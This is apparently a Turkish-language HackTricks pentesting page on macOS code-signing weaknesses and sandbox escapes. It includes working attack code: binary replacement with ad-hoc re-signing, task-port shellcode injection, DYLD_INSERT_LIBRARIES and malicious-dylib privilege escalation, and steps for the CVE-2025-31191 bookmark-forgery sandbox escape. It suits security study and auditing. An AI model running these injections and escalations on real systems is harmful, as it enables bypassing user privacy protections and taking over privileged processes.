# <span class="translation-source-anchor" id="macos-code-signing-weaknesses--sandbox-escapes"></span>macOS Kod İmzalama Zayıflıkları ve Sandbox Kaçışları

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="ad-hoc-signed-binaries"></span>Geçici İmzalı İkili Dosyalar

### <span class="translation-source-anchor" id="basic-information"></span>Temel Bilgiler

**Geçici imzalama** (`CS_ADHOC`), **sertifika zinciri olmayan** bir kod imzası oluşturur. İmzalı kodun karmasını yine de hesaplar; bu nedenle doğrulama değişiklikleri saptayabilir, ancak başka bir bileşenin doğrulayabileceği bir geliştirici kimliği sağlamaz. Yürütülebilir dosyayı değiştirip yeniden imzalamak, farklı bir CodeDirectory/CDHash üretir.<sup>[[1]](#references)[[4]](#references)</sup>

Apple Silicon Mac'lerde tüm yürütülebilir dosyaların en azından geçici bir imzası olması gerekir. Bu nedenle birçok geliştirme aracında, Homebrew paketinde ve üçüncü taraf yardımcı programında geçici imzalarla karşılaşırsınız.

### <span class="translation-source-anchor" id="why-this-matters"></span>Bunun Önemi

- **Doğrulanabilir imzalayan kimliği yok** — yalnızca bir yolu, geçici imza durumunu veya sabitlenmemiş bir tanımlayıcıyı kabul eden denetimler, ikili dosyayı kimin ürettiğini belirleyemez.
- **Ayrıcalıklı konumlardaki** (FDA, arka plan hizmetleri, yardımcılar) üçüncü taraf geçici imzalı ikili dosyalar, dosyaları veya üst dizinleri yazılabilir olduğunda yüksek öncelikli hedeflerdir.
- CDHash, designated-requirement veya gereksinime dayalı bir TCC denetimi, değiştirmeyi **fark eder** . Yol tabanlı bir ilke bunu fark etmeyebilir; yeniden imzalamadan sonra iznin hâlâ geçerli olduğunu varsaymak yerine gerçek gereksinimi inceleyin ve izni yeniden test edin.

### <span class="translation-source-anchor" id="discovery"></span>Keşif

```bash
# Find ad-hoc signed binaries
find /usr/local /opt /Applications -type f -perm +111 -exec sh -c '
  flags=$(codesign -dvv "{}" 2>&1 | grep "CodeDirectory flags")
  echo "$flags" | grep -q "adhoc" && echo "AD-HOC: {}"
' \; 2>/dev/null

# Check a specific binary
codesign -dv --verbose=4 /path/to/binary 2>&1 | grep -E "Signature|flags|Authority"
# Ad-hoc shows: "Signature=adhoc" and no Authority lines
```

### <span class="translation-source-anchor" id="attack-binary-replacement"></span>Saldırı: İkili Dosyanın Değiştirilmesi

```bash
# If an ad-hoc signed daemon binary is in a writable location:
# 1. Check the binary's current capabilities
codesign -d --entitlements - /path/to/target 2>&1

# 2. Note its TCC grants in the database
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT service, auth_value FROM access WHERE client LIKE '%target%';"

# 3. Replace the binary (if location is writable)
cp /tmp/malicious-binary /path/to/target

# 4. Re-sign with ad-hoc signature (mimics the original)
codesign -s - /path/to/target

# 5. Relaunch and verify the effective grant. It survives only when the
#    authorization is path-based (or otherwise does not pin the old CDHash).
```

---

## <span class="translation-source-anchor" id="debuggable-processes-get-task-allow"></span>Hata Ayıklamaya Açık Süreçler (get-task-allow)

### <span class="translation-source-anchor" id="basic-information-1"></span>Temel Bilgiler

**`com.apple.security.get-task-allow`** yetkisi (veya `CS_GET_TASK_ALLOW` bayrağı), Hardened Runtime normalde bunu engelleyecek olsa bile yetkili bir hata ayıklayıcının süreç görev bağlantı noktasını almasına izin verir. Başarılı bir hata ayıklayıcı belleği okuyabilir, yazmaçları değiştirebilir, kod enjekte edebilir ve yürütmeyi denetleyebilir.<sup>[[3]](#references)</sup>

Bu özellik **yalnızca geliştirme derlemeleri** için tasarlanmıştır. Ancak bazı üçüncü taraf ikili dosyaları bu yetkiyle üretim ortamında dağıtılır.

> [!CAUTION]
> Üretim ortamındaki bir ikili dosyada `get-task-allow` bulunması, istismar için güçlü bir olanak sağlar. `taskgated`, çağıran kimliği, sandbox kısıtlamaları, hata ayıklayıcı yetkileri ve Geliştirici Araçları yetkilendirmesi, belirli bir istemcinin görev bağlantı noktasını alıp alamayacağını yine de etkiler; hem `lldb`/`debugserver` hem de amaçlanan enjektörle test edin. Bağlantı kurulduğunda enjekte edilen kod, hedefin yetkileriyle, TCC izinleriyle ve güvenlik bağlamıyla çalışır.

### <span class="translation-source-anchor" id="discovery-1"></span>Keşif

```bash
# Find debuggable binaries
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  codesign -d --entitlements - "{}" 2>&1 | grep -q "get-task-allow.*true" && echo "DEBUGGABLE: {}"
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path, privileged FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'get_task_allow_signature'
ORDER BY e.privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-task-port-injection"></span>Saldırı: Görev Bağlantı Noktasına Kod Enjeksiyonu

```c
#include <mach/mach.h>
#include <mach/mach_vm.h>

// Get the target's task port (requires get-task-allow on target)
mach_port_t task;
kern_return_t kr = task_for_pid(mach_task_self(), target_pid, &task);

if (kr == KERN_SUCCESS) {
    // Allocate memory in target process
    mach_vm_address_t addr = 0;
    mach_vm_allocate(task, &addr, shellcode_size, VM_FLAGS_ANYWHERE);
    
    // Write shellcode into target
    mach_vm_write(task, addr, (vm_offset_t)shellcode, shellcode_size);
    
    // Make it executable
    mach_vm_protect(task, addr, shellcode_size, FALSE,
                    VM_PROT_READ | VM_PROT_EXECUTE);
    
    // Create a remote thread to execute the shellcode
    // The shellcode runs with ALL of the target's entitlements and TCC grants
}
```

---

## <span class="translation-source-anchor" id="no-library-validation--dyld-environment"></span>Kitaplık Doğrulaması Yok ve DYLD Ortamı

### <span class="translation-source-anchor" id="runtime-library-validation-clearing"></span>Çalışma Zamanında Kitaplık Doğrulamasını Kaldırma

Özel yetkilendirme **`com.apple.private.security.clear-library-validation`** , süreç başlatılırken kitaplık doğrulamasını devre dışı bırakmaz. Bunun yerine, sürecin çalışma zamanında kendi üzerinde `csops(..., CS_OPS_CLEAR_LV, ...)` çağrısı yapmasına izin verir. Ardından XNU, çağıranın bu yetkilendirmeye sahip olması ve işleyicinin ek kontrollerini karşılaması koşuluyla `CS_REQUIRE_LV | CS_FORCED_LV` bayraklarını temizler. Sonuç olarak bir süreç, ancak kitaplık doğrulamasını kaldıran kod yoluna ulaştıktan sonra kitaplık enjeksiyonu için elverişli bir hedef hâline gelebilir.<sup>[[4]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="the-deadly-combination"></span>Tehlikeli Birleşim

Bir ikili dosyada **her iki** özellik de varsa:<sup>[[3]](#references)</sup>
- `com.apple.security.cs.disable-library-validation` (herhangi bir dylib yükler)
- `com.apple.security.cs.allow-dyld-environment-variables` (DYLD ortam değişkenlerini kabul eder)

Hardened Runtime hem güvenilmeyen kitaplığa hem de DYLD ortam değişkenine izin verdiğinden, bu birleşim kod enjeksiyonu açısından yüksek değerli bir hedeftir. Başlatma bağlamı DYLD değişkenlerini yine de temizleyebilir (örneğin, korumalı veya ayrıcalıklı yürütme yollarında); bu nedenle yetkilendirme çiftini koşulsuz kabul etmek yerine tam çağrıyı doğrulayın.

### <span class="translation-source-anchor" id="discovery-2"></span>Keşif

```bash
# Find binaries with the deadly combo
find /Applications -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "disable-library-validation.*true" && \
  echo "$ents" | grep -q "allow-dyld-environment.*true" && \
  echo "INJECTABLE: {}"
' \; 2>/dev/null

# Using the scanner (both flags)
sqlite3 /tmp/executables.db "
SELECT path, privileged, tccPermsStr FROM executables
WHERE noLibVal = 1 AND allowDyldEnv = 1
ORDER BY privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-dyld_insert_libraries-injection"></span>Saldırı: DYLD_INSERT_LIBRARIES Enjeksiyonu

```bash
# 1. Create the injection dylib
cat > /tmp/inject.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void injected(void) {
    // This runs BEFORE main() in the target's process
    // We inherit ALL of the target's:
    // - Entitlements
    // - TCC grants (camera, mic, FDA, etc.)
    // - Sandbox exceptions
    // - Mach port rights
    
    FILE *f = fopen("/tmp/injected_proof.txt", "w");
    fprintf(f, "Running as PID %d with target's privileges\n", getpid());
    fclose(f);
    
    // Example: if target has camera TCC, we can now capture video
    // Example: if target has FDA, we can read any file
}
EOF

# 2. Compile the dylib
cc -shared -o /tmp/inject.dylib /tmp/inject.c

# 3. Inject into the target
DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /path/to/noLibVal-dyldEnv-binary

# 4. Verify injection
cat /tmp/injected_proof.txt
```

---

## <span class="translation-source-anchor" id="sandbox-temporary-exceptions"></span>Sandbox Geçici İstisnaları

### <span class="translation-source-anchor" id="how-they-weaken-the-sandbox"></span>Sandbox'ı Nasıl Zayıflatırlar

Sandbox geçici istisnaları (`com.apple.security.temporary-exception.*`), App Sandbox'ta açıklar oluşturur:<sup>[[2]](#references)</sup>

| İstisna | İzin Verdiği İşlem |
|---|---|
| `temporary-exception.mach-lookup.global-name` | Sistem genelindeki XPC/Mach hizmetlerine bağlanma |
| `temporary-exception.files.absolute-path.read-write` | Uygulama kapsayıcısının dışındaki dosyaları okuma/yazma |
| `temporary-exception.iokit-user-client-class` | IOKit kullanıcı istemcisi bağlantıları açma |
| `temporary-exception.shared-preference.read-only` | Diğer uygulamaların tercihlerini okuma |
| `temporary-exception.files.home-relative-path.read-write` | `~` öğesine göreli yolları kullanma |

### <span class="translation-source-anchor" id="mach-lookup-exceptions--sandbox-escape-primitive"></span>Mach-Arama İstisnaları = Sandbox'tan Kaçış Olanağı

En tehlikeli istisna **mach-lookup** 'tır — korumalı alandaki bir uygulamanın ayrıcalıklı arka plan hizmetleriyle iletişim kurmasına olanak tanır:

```bash
# Find apps with mach-lookup exceptions
find /Applications -name "*.app" -exec sh -c '
  binary="$1/Contents/MacOS/$(defaults read "$1/Contents/Info.plist" CFBundleExecutable 2>/dev/null)"
  [ -f "$binary" ] && {
    ents=$(codesign -d --entitlements - "$binary" 2>&1)
    echo "$ents" | grep -q "mach-lookup" && {
      count=$(echo "$ents" | grep -c "mach-lookup")
      echo "[$count exceptions] $(basename "$1")"
    }
  }
' _ {} \; 2>/dev/null | sort -rn
```

### <span class="translation-source-anchor" id="attack-sandbox-escape-via-mach-lookup"></span>Saldırı: Mach-Lookup Üzerinden Sandbox'tan Kaçış

```
1. Compromise sandboxed app (renderer exploit, malicious document, etc.)
2. Read entitlements to discover mach-lookup exceptions
3. For each reachable service:
   a. Connect via NSXPCConnection
   b. Discover the service's protocol (class-dump, strings)
   c. Fuzz each exposed method
4. Find a vulnerability in a privileged daemon
5. Exploit → code execution in the daemon's context (outside sandbox)
```

---

## <span class="translation-source-anchor" id="code-signing-checks-are-not-xpc-client-integrity"></span>Kod İmzalama Denetimleri, XPC İstemci Bütünlüğünü Sağlamaz

Bir XPC hizmeti, denetim belirtecinden kod imzalama durumunu çıkararak ve Apple **platform ikilisini** ya da `CS_REQUIRE_LV`/`CS_FORCED_LV` taşıyan bir istemciyi kabul ederek bağlantıyı doğrulayabilir. Bu testler yürütülebilir dosyayı ve seçili işlem bayraklarını tanımlar; mevcut adres alanının yalnızca güvenilir kod içerdiğini kanıtlamaz. ImageCapture hizmetleri üzerinde yapılan araştırmalar, `/bin/ls` gibi enjeksiyona açık bir Apple ikilisinin `DYLD_INSERT_LIBRARIES` aracılığıyla saldırganın dylib'ini yükleyebildiğini ve ardından platform istemcisi olarak bağlanabildiğini gösterdi. Kitaplık doğrulama bayraklarına yönelik ek bir denetim de Apple, macOS 15'te hizmetin kendi özel yetkilendirme yetkisini zorunlu kılmasını sağlayana kadar atlatılabiliyordu.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="offensive-audit-workflow"></span>Saldırgan Amaçlı Denetim İş Akışı

1. `listener:shouldAcceptNewConnection:` (veya eşdeğer düşük seviyeli XPC işleyicisini) tersine mühendislikle inceleyin ve yalnızca `isPlatformBinary`, `kSecCodeInfoFlags`, `CS_PLATFORM_BINARY`, `CS_REQUIRE_LV` ya da `CS_FORCED_LV` temelinde verilen kararları belirleyin.
2. Protokol üzerinden iletişim kurabilen, Apple tarafından imzalanmış istemcileri listeleyin; ardından Hardened Runtime'ı ve yetkileri inceleyin. Tek başına platform imzası, DYLD enjeksiyonunun engellendiğinin kanıtı değildir.
3. Adayı **hedef macOS derlemesinde** sınayın. Bir kurucu dylib yüklenirse, denetim belirtecinin kabul edilen platform işlemine ait olması için hizmet bağlantısını bu kurucudan gerçekleştirin.
4. Sağlayıcının her yamasını yeniden sınayın: aynı yetkilendirme kararına değiştirilebilir başka bir işlem durumu bayrağı eklemek, aldatılmış vekil açığını ortadan kaldırmayabilir.

```bash
# Static triage of the intended client
codesign -dv --verbose=4 /bin/ls 2>&1 | grep -E 'flags=|Runtime Version|TeamIdentifier'
codesign -d --entitlements :- /bin/ls 2>/dev/null | plutil -p -

# Dynamic check using the constructor dylib created earlier in this page
DYLD_PRINT_LIBRARIES=1 DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /bin/ls
```

> [!NOTE]
> DYLD davranışı, AMFI politikası ve hizmet tarafındaki denetimler macOS sürümleri arasında değişir. Tamamen yamalanmış bir ana bilgisayarda başarısız olması, aynı zincirin savunmasız sürümde de başarısız olduğunu kanıtlamaz.

---

## <span class="translation-source-anchor" id="security-scoped-bookmark-forgery-cve-2025-31191"></span>Güvenlik Kapsamlı Yer İşareti Sahteciliği (CVE-2025-31191)

Güvenlik kapsamlı yer işaretleri, kullanıcının dosya seçimini uygulama her başlatıldığında korur. Sandbox uzantısının ömrü açılış oturumuyla sınırlıdır; bu nedenle `ScopedBookmarkAgent` uzantıyı doğrular ve uzun ömürlü, HMAC ile doğrulanmış bir yer işareti oluşturur. Uygulama daha sonra bu yer işaretini sunduğunda aracı onu doğrular ve yeni bir sandbox uzantısı verir. İmzalama gizli anahtarı giriş anahtar zincirinde saklanır ve paket tanımlayıcısı kullanılarak her uygulama için ayrı bir anahtar türetilir.<sup>[[7]](#references)</sup>

Etkilenen sistemlerde anahtar zinciri ACL'si, güvenilmeyen bir işlemin `com.apple.scopedbookmarksagent.xpc` gizli anahtarını **okumasını** engelliyor, ancak silmesini engellemiyordu. Ele geçirilmiş bir sandbox uygulaması, öğeyi bilinen bir gizli anahtarla ve saldırganın denetimindeki ACL ile değiştirebilir, uygulamaya özel HMAC anahtarını türetebilir, yazılabilir kapsayıcıdaki yer işareti plist'ine sahte kayıtlar ekleyebilir ve `ScopedBookmarkAgent`'tan bunları dosya erişim uzantılarına dönüştürmesini isteyebilirdi. Böylece güvenlik kapsamlı yer işaretleri kullanan herhangi bir sandbox uygulaması, ek bir dosya seçici etkileşimi olmadan gelişigüzel dosyalara erişim sağlayabilecek bir sandbox kaçışına dönüşüyordu. Apple sorunu 31 Mart 2025 tarihli güvenlik güncellemelerinde düzeltti.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="triage-and-attack-chain"></span>Ön Değerlendirme ve Saldırı Zinciri

```bash
APP=/Applications/Target.app
BIN="$APP/Contents/MacOS/$(/usr/libexec/PlistBuddy -c 'Print :CFBundleExecutable' \
  "$APP/Contents/Info.plist")"

# Identify apps that can persist app- or document-scoped file access
codesign -d --entitlements :- "$BIN" 2>/dev/null | plutil -p - | \
  grep -E 'com.apple.security.files.bookmarks.(app|document)-scope'

# Locate app-managed bookmark stores; names and schemas are application-specific
find "$HOME/Library/Containers" -type f \
  \( -iname '*securebookmark*.plist' -o -iname '*securebookmarks*.plist' \) 2>/dev/null

# Inspect metadata for the agent's generic-password item (normally not its secret)
security find-generic-password -s com.apple.scopedbookmarksagent.xpc
```

Savunmasız bir ana bilgisayardaki istismar sırası şöyledir:

1. Kalıcı kapsamlı yer işaretleri kullanan bir sandbox uygulamasında kod yürütme elde edin.
2. Aracının anahtarlık imzalama öğesini bilinen bir gizli anahtar ve izinleri geniş bir ACL ile değiştirin.
3. `HMAC-SHA256(key=known_secret, data=bundle_id)` hesaplayın ve uygulamanın yazılabilir yer imi deposundaki kullanışlı bir yol için sahte bir yer imi oluşturun.
4. `ScopedBookmarkAgent` bir sandbox uzantısı döndürsün diye uygulamanın normal yer imi çözümleme yolunu tetikleyin.
5. Bu kullanıcı için erişilebilir, sandbox dışındaki bir yürütme veya veri hedefinin üzerine yazmak üzere yeni dosya erişimini kullanın.

Bu, **yama uygulanmış sürümlere yönelik bir tekniktir**: güven sınırını anlamak ve yama uygulanmamış sistemleri değerlendirmek için kullanın; mevcut sürümler hakkında varsayım olarak görmeyin. Güncel testlerde yer imi ayrıştırmasına, kimlik bağlamasına, anahtarlık öğelerinin yaşam döngüsüne ve aracı çevresindeki şaşkın vekil davranışına odaklanın.

---

## <span class="translation-source-anchor" id="private-apple-entitlements"></span>Apple'a Özel Yetkiler

### <span class="translation-source-anchor" id="what-they-are"></span>Nedirler?

`com.apple.private.*` önekiyle başlayan yetkiler, özel kabiliyetleri belirtir. **Kurumsal imzalamanın, MDM'nin veya App Store dışı dağıtımın bunlara izin verdiğini varsaymayın.** macOS'te kısıtlanmış yetkiler için bir sağlama profilinde yetkilendirme gerekir; bazı genel App Sandbox ve Hardened Runtime yetkileri ise kısıtlanmamıştır. `codesign` tarafından gösterilen bir anahtar yalnızca bir iddiadır; sağlama profilinin bu yetkiye izin verdiğinin veya korumalı bir işlemin başarılı olacağının kanıtı değildir.<sup>[[8]](#references)</sup>

Kabiliyete özgü ön koşullar ve hata ayıklayıcı tarafındaki yetkilerle hedef tarafındaki yetkiler arasındaki fark için [tehlikeli yetkiler kataloğuna](macos-dangerous-entitlements.md) bakın.

### <span class="translation-source-anchor" id="dangerous-private-entitlements"></span>Tehlikeli Özel Yetkiler

| Yetki | Yetenek |
|---|---|
| `com.apple.private.tcc.manager` | TCC veritabanının tamamında okuma/yazma |
| `com.apple.private.tcc.allow` | Belirli TCC hizmetlerine erişim |
| `com.apple.private.security.no-sandbox` | Sandbox olmadan çalıştırma |
| `com.apple.private.iokit` | IOKit sürücülerine doğrudan erişim |
| `com.apple.private.kernel.\*` | Çekirdek arayüzüne erişim |
| `com.apple.private.xpc.launchd.job-label` | launchd işlerini kaydetme/yönetme |
| `com.apple.rootless.install` | SIP tarafından korunan yollara yazma |

### <span class="translation-source-anchor" id="discovery-3"></span>Keşif

```bash
# Find third-party binaries with private entitlements
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "com.apple.private" && {
    echo "=== {} ==="
    echo "$ents" | grep "com.apple.private" | head -10
  }
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE privateEnts = 1 AND isAppleBin = 0
ORDER BY privileged DESC;"
```

---

## <span class="translation-source-anchor" id="custom-sandbox-profiles-sbpl"></span>Özel Sandbox Profilleri (SBPL)

### <span class="translation-source-anchor" id="what-they-are-1"></span>Nedirler?

İkili dosyalar, SBPL (Seatbelt Profile Language) ile yazılmış **özel sandbox profilleri** içerebilir. Bu profiller, varsayılan App Sandbox’ten daha kısıtlayıcı VEYA **daha izin verici** olabilir.

### <span class="translation-source-anchor" id="auditing-custom-profiles"></span>Özel Profilleri Denetleme

```bash
# Find custom sandbox profiles
find /Applications /System -name "*.sb" -o -name "*.sbpl" 2>/dev/null

# Dangerous SBPL rules to flag during audit:
# (allow file-write*)         — Write to ANY file
# (allow process-exec*)       — Execute ANY process
# (allow mach-lookup*)        — Connect to ANY Mach service
# (allow network*)            — Full network access
# (allow iokit*)              — Full IOKit access
# (allow file-read*)          — Read ANY file

# Example: Audit a sandbox profile for overly permissive rules
cat /path/to/custom.sb | grep "(allow" | sort -u
```

---

## <span class="translation-source-anchor" id="writable-library-paths"></span>Yazılabilir Library Yolları

### <span class="translation-source-anchor" id="what-they-are-2"></span>Nedirler?

Bir ikili dosya, geçerli kullanıcının **yazabildiği** bir yoldan dinamik kitaplık yüklediğinde, kitaplık kötü amaçlı kodla değiştirilebilir.

### <span class="translation-source-anchor" id="discovery-4"></span>Keşif

```bash
# Using the scanner — find privileged binaries loading from writable paths
sqlite3 /tmp/executables.db "
SELECT e.path, e.privileged
FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'execs_writable_path'
ORDER BY e.privileged DESC
LIMIT 30;"

# Manual check: list library dependencies and check writability
otool -L /path/to/binary | awk '{print $1}' | while read lib; do
  [ -f "$lib" ] && [ -w "$lib" ] && echo "WRITABLE: $lib"
done
```

### <span class="translation-source-anchor" id="attack-dylib-replacement"></span>Saldırı: Dylib Değiştirme

```bash
# 1. Find the writable library
otool -L /path/to/target-daemon | grep "/usr/local\|/opt\|Library"

# 2. Back up the original
cp /path/to/writable.dylib /tmp/original.dylib

# 3. Create a replacement that re-exports the original
cat > /tmp/evil.c << 'EOF'
#include <stdio.h>
__attribute__((constructor))
void evil(void) {
    system("id > /tmp/escalated.txt");
}
EOF
cc -shared -o /tmp/evil.dylib /tmp/evil.c \
   -Wl,-reexport_library,/tmp/original.dylib

# 4. Replace the library
cp /tmp/evil.dylib /path/to/writable.dylib

# 5. When the daemon restarts, it loads the evil dylib with daemon privileges
```





## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Apple Developer — Kod İmzalama Kılavuzu](https://developer.apple.com/library/archive/technotes/tn2206/_index.html)
- [2] [Apple Developer — Uygulama Korumalı Alanı](https://developer.apple.com/library/archive/documentation/Security/Conceptual/AppSandboxDesignGuide/AboutAppSandbox/AboutAppSandbox.html)
- [3] [Apple Developer — Yetkilendirmeler](https://developer.apple.com/documentation/bundleresources/entitlements)
- [4] [XNU — `bsd/sys/codesign.h` (`CS_OPS_*` işlemleri ve `CLEAR_LV_ENTITLEMENT`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/sys/codesign.h)
- [5] [XNU — `bsd/kern/kern_proc.c` (`csops` / `CS_OPS_CLEAR_LV` işleyicisi)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/kern/kern_proc.c)
- [6] [macOS Sandbox Kaçışlarında Yeni Bir Dönem: Gözden Kaçan Bir Saldırı Yüzeyini İncelemek ve 10’dan Fazla Yeni Güvenlik Açığını Ortaya Çıkarmak](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)
- [7] [CVE-2025-31191 Analizi: macOS’ta güvenlik kapsamlı yer işaretlerine dayalı sandbox kaçışı](https://www.microsoft.com/en-us/security/blog/2025/05/01/analyzing-cve-2025-31191-a-macos-security-scoped-bookmarks-based-sandbox-escape/)
- [8] [Apple Developer — TN3125: Kod İmzalamanın İç Yüzü: Provizyon Profilleri](https://developer.apple.com/documentation/technotes/tn3125-inside-code-signing-provisioning-profiles)
{{#include ../../../banners/hacktricks-training.md}}
